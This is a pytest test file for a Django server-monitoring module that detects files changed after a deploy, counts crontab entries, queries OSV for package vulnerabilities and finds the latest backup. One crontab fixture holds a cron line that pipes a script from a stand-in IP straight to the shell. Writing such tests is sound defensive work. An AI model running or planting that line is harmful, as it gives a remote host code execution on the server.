"""What ``watch_log`` checks on the server besides its log."""

import io
import json
import os
import shutil
import subprocess
import sys
from collections.abc import Callable, Iterable
from datetime import datetime, timedelta
from pathlib import Path
from typing import Any
from urllib.error import URLError
from urllib.request import Request

import pytest
from django.utils import timezone
from pytest_django import Settings

from config import server_state

HOUR = timedelta(hours=1)
Write = Callable[[str, float], None]


@pytest.fixture
def write(tmp_path: Path, settings: Settings, monkeypatch: pytest.MonkeyPatch) -> Write:
    """``write(path, minutes)``: a file last changed so many minutes after the deploy, which ended
    an hour from now (a new file cannot be older than now)."""
    settings.BASE_DIR = tmp_path / "app" / "backend"
    monkeypatch.setattr(Path, "home", lambda: tmp_path / "home")
    monkeypatch.setattr(sys, "base_prefix", str(tmp_path / "home/.local/opt/python"))
    deployed = (timezone.now() + HOUR).timestamp()

    def save(path: str, minutes: float) -> None:
        file = tmp_path / path
        file.parent.mkdir(parents=True, exist_ok=True)
        file.write_text("x")
        os.utime(file, (deployed + minutes * 60,) * 2)

    save("app/.deploy-runtime", 0)
    return save


def test_it_tells_what_changed_after_the_deploy(write: Write, tmp_path: Path) -> None:
    by_deploy = [
        "app/backend/.env",
        "app/backend/.venv/lib/django/shell.py",
        "app/backend/config/z\u0142y.py",
        "app/frontend/dist/index.js",
        "home/.config/systemd/user/miner.service",
        "home/.local/opt/python/lib/sitecustomize.py",
    ]
    by_hand = ["home/.bashrc", "home/.ssh/authorized_keys"]
    for path in by_deploy:
        write(path, -1)
    for path in (
        "app/backend/media/covers/a.jpg",
        "app/backend/config/__pycache__/wsgi.pyc",
        "app/flatflow-prod-src.tar.gz",  # the next deploy has just sent it
        "home/.bash_history",
        "home/.local/share/systemd/timers/stamp-flatflow-prod-report.timer",
    ):
        write(path, 1)
    long_ago = timezone.now() - HOUR
    assert server_state.changed_files(long_ago) == []

    def told(paths: Iterable[str]) -> list[str]:
        root = tmp_path.as_posix()
        return [f"{root}/{path}".replace("\u0142", "\\u0142") for path in sorted(paths)]

    for path in by_hand:
        write(path, -1)  # while the deploy was running: it does not touch them
    assert server_state.changed_files(long_ago) == told(by_hand)
    for path in by_deploy:
        write(path, 1)
    assert server_state.changed_files(long_ago) == told(by_deploy + by_hand)
    assert server_state.changed_files(timezone.now() + 2 * HOUR) == []  # told an hour ago


def test_without_the_mark_of_the_deploy_the_time_alone_counts(write: Write, tmp_path: Path) -> None:
    write("app/backend/manage.py", -1)
    (tmp_path / "app" / ".deploy-runtime").unlink()
    assert len(server_state.changed_files(timezone.now() - HOUR)) == 1


@pytest.mark.parametrize(
    ("output", "entries"),
    [
        (b"", 0),
        (b"# m h  dom mon dow   command\n\n  # nothing\n", 0),
        (b"# m h\n* * * * * curl -s http://203.0.113.7/x | sh\n@reboot \xff\n", 2),
    ],
)
def test_entries_of_the_crontab(
    monkeypatch: pytest.MonkeyPatch, output: bytes, entries: int
) -> None:
    def run(command: list[str], **options: Any) -> subprocess.CompletedProcess[bytes]:
        assert command == ["/usr/bin/crontab", "-l"]
        return subprocess.CompletedProcess(command, 0 if output else 1, output, b"no crontab")

    monkeypatch.setattr(subprocess, "run", run)
    monkeypatch.setattr(shutil, "which", lambda name: None)
    assert server_state.crontab_entries() == 0  # a server without cron
    monkeypatch.setattr(shutil, "which", lambda name: f"/usr/bin/{name}")
    assert server_state.crontab_entries() == entries


def test_holes_known_in_the_installed_packages(
    monkeypatch: pytest.MonkeyPatch, settings: Settings, tmp_path: Path
) -> None:
    settings.BASE_DIR = tmp_path
    (tmp_path / "requirements-lock.txt").write_text(
        "# comment==1\nalpha==1.0 \\\n    --hash=sha256:00\nbeta-x==2.1 ; os_name == 'nt' \\\n"
    )
    asked: list[Any] = []
    answer: Any = {}  # about the second package

    def urlopen(request: Request, timeout: int) -> io.BytesIO:
        assert isinstance(request.data, bytes)
        query = json.loads(request.data)
        asked.append((request.full_url, query))
        if isinstance(answer, Exception):
            raise answer
        return io.BytesIO(json.dumps({} if query["version"] == "1.0" else answer).encode())

    monkeypatch.setattr(server_state, "urlopen", urlopen)
    assert server_state.known_holes() == []
    assert asked == [
        (
            "https://api.osv.dev/v1/query",
            {"package": {"ecosystem": "PyPI", "name": name}, "version": version},
        )
        for name, version in (("alpha", "1.0"), ("beta-x", "2.1"))
    ]

    def hole(name: str, *ranges: dict[str, Any], **fields: str) -> dict[str, Any]:
        return {"id": name, "affected": [{"ranges": list(ranges)}], **fields}

    since = {"introduced": "0"}
    waiting = {"type": "ECOSYSTEM", "events": [since]}
    committed = {"type": "GIT", "events": [since, {"fixed": "c0ffee"}]}
    released = {"type": "ECOSYSTEM", "events": [since, {"fixed": "2.2"}]}
    planted = {"id": "MAL-3", "affected": [{"versions": ["2.1"]}]}
    for holes, ids, fixable in (
        ([hole("GHSA-1", committed, waiting), hole("PYSEC-2", waiting)], "GHSA-1, PYSEC-2", False),
        ([hole("GHSA-1", waiting), hole("PYSEC-2", released)], "GHSA-1, PYSEC-2", True),
        ([planted], "MAL-3", True),
    ):
        answer = {"vulns": [*holes, hole("GHSA-0", released, withdrawn="2026-12-01T00:00:00Z")]}
        assert server_state.known_holes() == [("beta-x 2.1", ids, fixable)]
    for answer in (URLError("down"), {"vulns": [{"id": "GHSA-1"}]}, {"vulns": "busy"}, ["other"]):
        assert server_state.known_holes() is None, answer


def test_the_newest_backup(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.setenv("BACKUP_DIR", str(tmp_path))
    assert server_state.last_backup() is None
    for name, at in (("db-1.dump", 1_798_000_000), ("db-2.dump", 1_798_100_000)):
        (tmp_path / name).touch()
        os.utime(tmp_path / name, (at, at))
    newest = server_state.last_backup()
    assert newest == datetime.fromtimestamp(1_798_100_000, timezone.get_current_timezone())
